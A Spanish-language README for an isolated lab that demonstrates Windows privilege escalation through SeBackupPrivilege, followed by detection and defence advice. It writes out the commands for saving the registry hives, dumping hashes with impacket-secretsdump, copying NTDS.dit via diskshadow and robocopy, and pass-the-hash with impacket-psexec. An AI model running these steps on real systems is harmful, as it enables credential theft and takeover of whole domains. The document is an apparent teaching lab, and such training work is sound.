# Laboratorio — SeBackupPrivilege

PoC de escalada por **SeBackupPrivilege** en una VM de Windows **aislada**.
Solo con fines educativos.

## Técnica
`SeBackupPrivilege` concede a su poseedor **semántica de copia de seguridad**: puede **leer
cualquier fichero saltándose las ACL**. No da SYSTEM directamente, pero permite leer ficheros
protegidos como las **hives del registro** (`SAM`, `SYSTEM`, `SECURITY`) o, en un Controlador de
Dominio, **`NTDS.dit`**. De ahí se extraen los hashes y se hace **Pass-the-Hash** como Administrador.

## Uso
1. `setup-vulnerable.ps1`  — (Admin) crea `lowpriv` / `Lab12345!` y le concede `SeBackupPrivilege`
   vía `secedit`.  Entra como lowpriv **por WinRM** (`evil-winrm` o `Enter-PSSession localhost`): en la consola UAC filtra el privilegio.
2. `exploit.ps1`           — (lowpriv) `reg save` de SAM/SYSTEM/SECURITY en `C:\Users\Public`.
   Luego, en Kali:
   ```
   impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
   impacket-psexec -hashes :<NThash_Administrator> Administrator@<IP>     # Pass-the-Hash -> SYSTEM
   ```
3. `cleanup.ps1`           — (Admin) revoca el privilegio, borra hives y usuario.

> En un DC el objetivo es `NTDS.dit` (está en uso): se copia con `diskshadow` + `robocopy /b`
> y se vuelca con `secretsdump -ntds ntds.dit -system sys.hive LOCAL` (hashes de todo el dominio).

## Detección / defensa
- Auditar quién tiene `SeBackupPrivilege` (`whoami /priv`, GPO "Back up files and directories").
- Solo Administradores / Backup Operators de confianza deberían tenerlo.
- Monitorizar `reg save` de SAM/SECURITY y el uso de `diskshadow` por cuentas no administrativas.
- LAPS para que el hash del Administrador local no sirva en otras máquinas.
